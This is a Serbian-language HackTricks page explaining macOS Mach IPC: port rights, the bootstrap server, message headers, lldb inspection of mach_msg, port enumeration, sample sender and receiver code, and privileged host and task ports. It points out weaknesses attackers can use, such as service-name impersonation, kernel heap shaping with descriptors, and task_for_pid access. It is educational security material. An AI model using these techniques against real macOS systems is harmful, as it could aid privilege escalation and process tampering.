# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - međuprocesna komunikacija

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Mach razmena poruka putem portova

### <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

Mach koristi **zadatke** kao **najmanju jedinicu** za deljenje resursa, a svaki zadatak može sadržati **više niti**. Ovi **zadaci i niti odgovaraju POSIX procesima i nitima u odnosu 1:1**.

Komunikacija između zadataka odvija se putem Mach međuprocesne komunikacije (IPC), uz korišćenje jednosmernih komunikacionih kanala. **Poruke se prenose između portova**, koji funkcionišu kao **redovi poruka** kojima upravlja kernel.

**Port** je **osnovni** element Mach IPC-a. Može se koristiti za **slanje i primanje poruka**.

Svaki proces ima **IPC tabelu** u kojoj se mogu pronaći **Mach portovi procesa**. Ime Mach porta zapravo je broj (pokazivač na objekat kernela).

Proces takođe može da pošalje ime porta, zajedno sa određenim pravima, **drugom zadatku**, a kernel će obezbediti da se odgovarajući unos pojavi u **IPC tabeli drugog zadatka**.

### <span class="translation-source-anchor" id="port-rights"></span>Prava nad portovima

Prava nad portovima određuju koje operacije zadatak može da obavlja i ključna su za ovu komunikaciju. Moguća **prava nad portovima** su ([definicije su odavde](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Pravo na primanje**, koje omogućava primanje poruka poslatih portu. Mach portovi su MPSC redovi (više proizvođača, jedan potrošač), što znači da u celom sistemu za svaki port može postojati **samo jedno pravo na primanje** (za razliku od cevi, kod kojih više procesa može imati deskriptore datoteka za čitajući kraj iste cevi).
  - **Zadatak sa pravom Receive** može da prima poruke i **kreira prava Send**, koja omogućavaju slanje poruka. U početku **samo sam zadatak ima pravo Receive nad svojim portom**.
  - Ako nosilac prava Receive **prestane da postoji** ili ukine to pravo, **pravo Send postaje beskorisno (mrtvo ime).**
- **Pravo na slanje**, koje omogućava slanje poruka portu.
  - Pravo Send može da se **klonira**, pa zadatak koji ga poseduje može da ga klonira i **dodeli trećem zadatku**.
  - Imajte u vidu da se **prava nad portovima** mogu i **prenositi** putem Mach poruka.
- **Pravo na jednokratno slanje**, koje omogućava slanje jedne poruke portu, nakon čega nestaje.
  - Ovo pravo **ne može** da se **klonira**, ali može da se **premesti**.
- **Pravo nad skupom portova**, koje se odnosi na _skup portova_, a ne na jedan port. Preuzimanje poruke iz skupa portova preuzima poruku iz jednog od portova koje taj skup sadrži. Skupovi portova mogu se koristiti za istovremeno osluškivanje više portova, slično kao `select`/`poll`/`epoll`/`kqueue` u Unix-u.
- **Mrtvo ime**, koje nije stvarno pravo nad portom, već samo rezervisano mesto. Kada se port uništi, sva postojeća prava nad njim pretvaraju se u mrtva imena.

**Zadaci mogu drugima da prenesu prava SEND**, čime im omogućavaju da šalju poruke nazad. **Prava SEND mogu i da se kloniraju, pa zadatak može da umnoži pravo i dodeli ga trećem zadatku**. To, zajedno sa posredničkim procesom poznatim kao **bootstrap server**, omogućava efikasnu komunikaciju između zadataka.

### <span class="translation-source-anchor" id="file-ports"></span>Portovi datoteka

Portovi datoteka omogućavaju da se deskriptori datoteka obuhvate Mach portovima (pomoću prava nad Mach portovima). Moguće je kreirati `fileport` od datog deskriptora datoteke pomoću `fileport_makeport` i kreirati deskriptor datoteke od `fileport` pomoću `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Uspostavljanje komunikacije

Kao što je ranije pomenuto, prava je moguće slati pomoću Mach poruka, ali **ne možete poslati pravo ako već nemate pravo** da pošaljete Mach poruku. Kako se onda uspostavlja prva komunikacija?

Za to je zadužen **bootstrap server** (**launchd** na Mac-u): pošto **svako može da dobije pravo SEND za bootstrap server**, moguće je od njega zatražiti pravo na slanje poruke drugom procesu:

1. Zadatak **A** kreira **novi port** i dobija **pravo RECEIVE** nad njim.
2. Zadatak **A**, kao nosilac prava RECEIVE, **generiše pravo SEND za port**.
3. Zadatak **A** uspostavlja **vezu** sa **bootstrap serverom** i **šalje mu pravo SEND** za port koji je kreirao na početku.
   - Imajte u vidu da svako može da dobije pravo SEND za bootstrap server.
4. Zadatak A šalje poruku `bootstrap_register` bootstrap serveru da **poveže dati port sa imenom** kao što je `com.apple.taska`
5. Zadatak **B** komunicira sa **bootstrap serverom** da bi obavio bootstrap **pretragu servisa** po imenu (`bootstrap_lookup`). Da bi bootstrap server mogao da odgovori, zadatak B mu u poruci za pretragu šalje **pravo SEND za port koji je prethodno kreirao**. Ako je pretraga uspešna, **server umnožava pravo SEND** koje je primio od zadatka A i **prenosi ga zadatku B**.
   - Imajte u vidu da svako može da dobije pravo SEND za bootstrap server.
6. Zahvaljujući tom pravu SEND, **zadatak B** može da **pošalje** **poruku** **zadatku A**.
7. Za dvosmernu komunikaciju zadatak **B** obično kreira novi port sa pravom **RECEIVE** i pravom **SEND**, pa **pravo SEND dodeljuje zadatku A** kako bi on mogao da šalje poruke zadatku B (dvosmerna komunikacija).

Bootstrap server **ne može da proveri autentičnost** imena servisa koje zadatak navodi. To znači da bi **zadatak** potencijalno mogao **da se predstavi kao bilo koji sistemski zadatak**, na primer tako što bi lažno **tvrdio da koristi ime servisa za autorizaciju**, a zatim odobravao svaki zahtev.

Zato Apple čuva **imena servisa koje obezbeđuje sistem** u bezbednim konfiguracionim datotekama, smeštenim u direktorijumima **zaštićenim SIP-om**: `/System/Library/LaunchDaemons` i `/System/Library/LaunchAgents`. Uz svako ime servisa **čuva se i pridružena binarna datoteka**. Bootstrap server kreira i zadržava **pravo RECEIVE za svako od tih imena servisa**.

Za ove unapred definisane servise **postupak pretrage se neznatno razlikuje**. Kada se traži ime servisa, launchd dinamički pokreće servis. Novi tok rada izgleda ovako:

- Zadatak **B** pokreće bootstrap **pretragu** po imenu servisa.
- **launchd** proverava da li je zadatak pokrenut i, ako nije, **pokreće** ga.
- Zadatak **A** (servis) obavlja **bootstrap prijavu** (`bootstrap_check_in()`). Tada **bootstrap** server kreira pravo SEND, zadržava ga i **prenosi pravo RECEIVE zadatku A**.
- launchd umnožava **pravo SEND i šalje ga zadatku B**.
- Zadatak **B** kreira novi port sa pravom **RECEIVE** i pravom **SEND**, pa **pravo SEND dodeljuje zadatku A** (servisu) kako bi on mogao da šalje poruke zadatku B (dvosmerna komunikacija).

Međutim, ovaj postupak se primenjuje samo na unapred definisane sistemske zadatke. Nesistemski zadaci i dalje funkcionišu onako kako je prvobitno opisano, što bi potencijalno moglo da omogući lažno predstavljanje.

> [!CAUTION]
> Zato launchd nikada ne sme da otkaže, jer će u suprotnom otkazati ceo sistem.

### <span class="translation-source-anchor" id="mach-message"></span><span class="translation-source-anchor" id="a-mach-message"></span>Mach poruka

[Više informacija potražite ovde](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Funkcija `mach_msg`, koja je u suštini sistemski poziv, koristi se za slanje i primanje Mach poruka. Funkcija zahteva da poruka koja se šalje bude prvi argument. Ta poruka mora da počne strukturom `mach_msg_header_t`, iza koje sledi stvarni sadržaj poruke. Struktura je definisana ovako:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Procesi koji poseduju _**pravo na prijem**_ mogu da primaju poruke preko Mach porta. Nasuprot tome, **pošiljaocima** se dodeljuje _**pravo na slanje**_ ili _**pravo na jednokratno slanje**_. Pravo na jednokratno slanje služi isključivo za slanje jedne poruke, nakon čega prestaje da važi.<sup>[[11]](#references)</sup>

Početno polje **`msgh_bits`** je bitmapa:

- Prvi bit (najznačajniji) označava da je poruka složena (više o tome u nastavku)
- Treći i četvrti bit koristi kernel
- **5 bitova najmanje težine drugog bajta** može se koristiti za **voucher**: još jedan tip porta za slanje kombinacija ključ/vrednost.
- **5 bitova najmanje težine trećeg bajta** može se koristiti za **lokalni port**
- **5 bitova najmanje težine četvrtog bajta** može se koristiti za **udaljeni port**

Tipovi koji se mogu navesti za voucher, lokalni i udaljeni port su (prema [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Na primer, `MACH_MSG_TYPE_MAKE_SEND_ONCE` može da se koristi da **naznači** da za ovaj port treba izvesti i preneti **pravo** tipa **send-once**. Može se navesti i `MACH_PORT_NULL` kako primalac ne bi mogao da odgovori.

Da bi se ostvarila jednostavna **dvosmerna komunikacija**, proces može da navede **mach port** u mach **zaglavlju poruke**, koji se naziva _port za odgovor_ (**`msgh_local_port`**), preko kojeg **primalac** poruke može **da pošalje odgovor** na tu poruku.

> [!TIP]
> Imajte na umu da se ova vrsta dvosmerne komunikacije koristi u XPC porukama za koje se očekuje odgovor (`xpc_connection_send_message_with_reply` i `xpc_connection_send_message_with_reply_sync`). Ali **obično se kreiraju različiti portovi** radi uspostavljanja dvosmerne komunikacije, kao što je prethodno objašnjeno.

Ostala polja zaglavlja poruke su:

- `msgh_size`: veličina celog paketa.
- `msgh_remote_port`: port preko kojeg se ova poruka šalje.
- `msgh_voucher_port`: [mach vaučeri](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: ID ove poruke, koji primalac tumači.

> [!CAUTION]
> Imajte na umu da se **mach poruke šalju preko `mach port`**, koji je komunikacioni kanal sa **jednim primaocem** i **više pošiljalaca**, ugrađen u mach kernel. **Više procesa** može **da šalje poruke** na mach port, ali u svakom trenutku samo **jedan proces može da čita** sa njega.

Poruke se sastoje od zaglavlja **`mach_msg_header_t`**, iza kojeg slede **telo** i **završni deo** (ako postoji), a mogu i da daju dozvolu za odgovor. U tim slučajevima, kernel samo treba da prosledi poruku od jednog taska do drugog.

**Završni deo** čine **informacije koje kernel dodaje poruci** (korisnik ne može da ih postavi), a koje se pri prijemu poruke mogu zatražiti pomoću flagova `MACH_RCV_TRAILER_<trailer_opt>` (mogu se zatražiti različite informacije).

#### <span class="translation-source-anchor" id="complex-messages"></span>Složene poruke

Međutim, postoje i druge, **složenije** poruke, poput onih kojima se prenose dodatna prava nad portovima ili deli memorija, kod kojih kernel takođe treba da prenese te objekte primaocu. U tim slučajevima postavlja se bit najveće težine u zaglavlju `msgh_bits`.

Mogući deskriptori za prenos definisani su u [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

U 32-bitnom režimu svi deskriptori imaju 12 B, a tip deskriptora nalazi se u 11. bajtu. U 64-bitnom režimu veličine variraju.

> [!CAUTION]
> Kernel će kopirati deskriptore iz jednog zadatka u drugi, ali će najpre **napraviti kopiju u memoriji kernela**. Ova tehnika, poznata kao „Feng Shui“, korišćena je u nekoliko exploita da bi se kernel naveo da **kopira podatke unutar sopstvene memorije** tako što proces šalje deskriptore samom sebi. Proces zatim može da primi poruke (kernel će ih osloboditi).
>
> Moguće je i **poslati prava nad portom ranjivom procesu**, pa će se ta prava jednostavno pojaviti u procesu (čak i ako ih on ne obrađuje).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>API-ji za Mach portove

Imajte na umu da su portovi povezani s prostorom imena zadatka, pa se pri pravljenju ili traženju porta koristi i prostor imena zadatka (više o tome u `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Pravljenje** porta.
  - `mach_port_allocate` može da napravi i **skup portova**: pravo prijema nad grupom portova. Kad god se primi poruka, naznačeno je s kog porta je stigla.
- `mach_port_allocate_name`: Promena imena porta (podrazumevano je to 32-bitni ceo broj)
- `mach_port_names`: Dobijanje imena portova iz ciljnog procesa
- `mach_port_type`: Dobijanje prava koja zadatak ima nad imenom
- `mach_port_rename`: Preimenovanje porta (kao dup2 za deskriptore datoteka)
- `mach_port_allocate`: Dodeljivanje novog RECEIVE, PORT_SET ili DEAD_NAME
- `mach_port_insert_right`: Pravljenje novog prava nad portom za koji imate RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Funkcije koje se koriste za **slanje i prijem Mach poruka**. Verzija sa prepisivanjem omogućava da se za prijem poruke navede drugi bafer (druga verzija će samo ponovo koristiti isti bafer).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Otklanjanje grešaka u mach_msg

Pošto se funkcije **`mach_msg`** i **`mach_msg_overwrite`** koriste za slanje i prijem poruka, postavljanje tačke prekida na njima omogućilo bi pregled poslatih i primljenih poruka.

Na primer, počnite da otklanjate greške u bilo kojoj aplikaciji u kojoj to možete da radite, jer će ona učitati **`libSystem.B` koji će koristiti ovu funkciju**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Da biste dobili argumente za **`mach_msg`**, proverite registre. Ovo su argumenti (iz [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Preuzmite vrednosti iz registara:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Pregledajte zaglavlje poruke i proverite prvi argument:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Ta vrsta `mach_msg_bits_t` je veoma česta jer omogućava odgovor.

### <span class="translation-source-anchor" id="enumerisanje-portova"></span><span class="translation-source-anchor" id="enumerate-ports"></span>Enumeracija portova

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**Ime** je podrazumevano ime dodeljeno portu (pogledajte kako se **povećava** u prva 3 bajta). **`ipc-object`** je **zamaskirani** jedinstveni **identifikator** porta.\
Obratite pažnju i na to kako portovi koji imaju samo pravo **`send`** **identifikuju vlasnika** porta (ime porta + pid).\
Obratite pažnju i na upotrebu **`+`** za označavanje **drugih zadataka povezanih sa istim portom**.

Moguće je koristiti i [**procesxp**](https://www.newosxbook.com/tools/procexp.html) da biste videli **imena registrovanih servisa** (uz isključen SIP zbog potrebe za `com.apple.system-task-port`):

```
procesp 1 ports
```

Ovaj alat možete instalirati na iOS tako što ćete ga preuzeti sa [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Primer koda

Obratite pažnju na to kako **pošiljalac** **alocira** port, kreira **pravo na slanje** za ime `org.darlinghq.example` i šalje ga **bootstrap serveru**, dok je pošiljalac zatražio **pravo na slanje** za to ime i iskoristio ga da **pošalje poruku**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Privilegovani portovi

Neki posebni portovi omogućavaju zadatku da **izvrši određene osetljive radnje ili pristupi određenim osetljivim podacima** kada nad njima ima prava **SEND**. Ovi portovi su zanimljivi iz perspektive napadača zbog svojih mogućnosti, ali i zbog mogućnosti da se **prava SEND dele između zadataka**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Posebni portovi hosta

Ovi portovi su predstavljeni brojem.

Prava **SEND** mogu se dobiti pozivanjem **`host_get_special_port`**, a prava **RECEIVE** pozivanjem **`host_set_special_port`**. Međutim, oba poziva zahtevaju port **`host_priv`**, kojem može da pristupi samo root. Pored toga, ranije je root mogao da pozove **`host_set_special_port`** i preuzme kontrolu nad proizvoljnim portom, što je, na primer, omogućavalo zaobilaženje potpisa koda preuzimanjem kontrole nad `HOST_KEXTD_PORT` (SIP to sada sprečava).

Podeljeni su u 2 grupe: **prvih 7 portova pripada kernelu**; port 1 je `HOST_PORT`, port 2 je `HOST_PRIV_PORT` , port 3 je `HOST_IO_MASTER_PORT`, a port 7 je `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Portovi **od** broja **8** nadalje **pripadaju sistemskim demonima**, a njihove deklaracije mogu se naći u [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Port hosta**: Ako proces ima pravo **SEND** nad ovim portom, može da dobije **informacije** o **sistemu** pozivanjem njegovih rutina, kao što su:
  - `host_processor_info`: Dobijanje informacija o procesoru
  - `host_info`: Dobijanje informacija o hostu
  - `host_virtual_physical_table_info`: Tabela virtuelnih/fizičkih stranica (zahteva MACH_VMDEBUG)
  - `host_statistics`: Dobijanje statistike hosta
  - `mach_memory_info`: Dobijanje rasporeda memorije kernela
- **Privilegovani port hosta**: Proces sa pravom **SEND** nad ovim portom može da izvršava **privilegovane radnje**, kao što su prikazivanje podataka o pokretanju sistema ili pokušaj učitavanja ekstenzije kernela. **Proces mora da bude root** da bi dobio ovu dozvolu.
  - Pored toga, za pozivanje API-ja **`kext_request`** potrebni su dodatni entitlements **`com.apple.private.kext*`**, koji se dodeljuju samo Apple binarnim datotekama.
  - Ostale rutine koje se mogu pozvati su:
    - `host_get_boot_info`: Dobijanje `machine_boot_info()`
    - `host_priv_statistics`: Dobijanje privilegovane statistike
    - `vm_allocate_cpm`: Dodeljivanje neprekidnog bloka fizičke memorije
    - `host_processors`: Slanje prava procesorima hosta
    - `mach_vm_wire`: Obezbeđivanje stalne prisutnosti memorije
  - Pošto **root** može da dobije ovu dozvolu, mogao bi da pozove `host_set_[special/exception]_port[s]` da **preuzme kontrolu nad posebnim portovima hosta ili portovima za izuzetke**.

Moguće je **videti sve posebne portove hosta** pokretanjem:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="posebni-portovi-task-a"></span><span class="translation-source-anchor" id="task-special-ports"></span>Specijalni portovi zadatka

Ovo su portovi rezervisani za dobro poznate servise. Moguće ih je dobiti ili postaviti pozivanjem `task_[get/set]_special_port`. Mogu se pronaći u `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

Od [ovde](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[pravo slanja za sopstveni zadatak]: Port koji se koristi za upravljanje ovim zadatkom. Koristi se za slanje poruka koje utiču na zadatak. To je port koji vraća **mach_task_self (pogledajte Portovi zadataka u nastavku)**.
- **TASK_BOOTSTRAP_PORT**\[bootstrap pravo slanja]: Bootstrap port zadatka. Koristi se za slanje poruka kojima se zahteva vraćanje portova drugih sistemskih servisa.
- **TASK_HOST_NAME_PORT**\[pravo slanja za sopstveni host]: Port koji se koristi za traženje informacija o hostu na kojem se zadatak nalazi. To je port koji vraća **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[pravo slanja za ledger]: Port koji označava izvor iz kojeg ovaj zadatak dobija svoju ožičenu memoriju kernela.
- **TASK_PAGED_LEDGER_PORT**\[pravo slanja za ledger]: Port koji označava izvor iz kojeg ovaj zadatak dobija svoju podrazumevanu upravljanu memoriju.

### <span class="translation-source-anchor" id="task-ports"></span>Portovi zadataka

Mach prvobitno nije imao „procese”, već „zadatke”, koji su se smatrali nečim nalik kontejnerima za niti. Kada je Mach spojen sa BSD-om, **svaki zadatak je povezan sa BSD procesom**. Zato svaki BSD proces ima podatke koji su mu potrebni da bude proces, a svaki Mach zadatak ima i svoje unutrašnje mehanizme (osim nepostojećeg procesa sa PID-om 0, koji je `kernel_task`).

Postoje dve veoma zanimljive funkcije povezane s tim:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Pribavlja pravo SEND za port zadatka povezanog sa procesom navedenim pomoću `pid` i daje ga naznačenom `target_task_port` (što je obično zadatak pozivaoca koji je koristio `mach_task_self()`, ali može biti i SEND port za drugi zadatak).
- `pid_for_task(task, &pid)`: Na osnovu prava SEND za zadatak, pronalazi PID sa kojim je taj zadatak povezan.

Da bi obavljao radnje unutar sebe, zadatku je bilo potrebno pravo `SEND` nad samim sobom, koje dobija pozivanjem `mach_task_self()` (koji koristi `task_self_trap` (28)). Sa tom dozvolom zadatak može da obavlja više radnji, kao što su:

- `task_threads`: Pribavljanje prava SEND za sve portove niti zadatka
- `task_info`: Pribavljanje informacija o zadatku
- `task_suspend/resume`: Suspendovanje ili nastavljanje zadatka
- `task_[get/set]_special_port`
- `thread_create`: Kreiranje niti
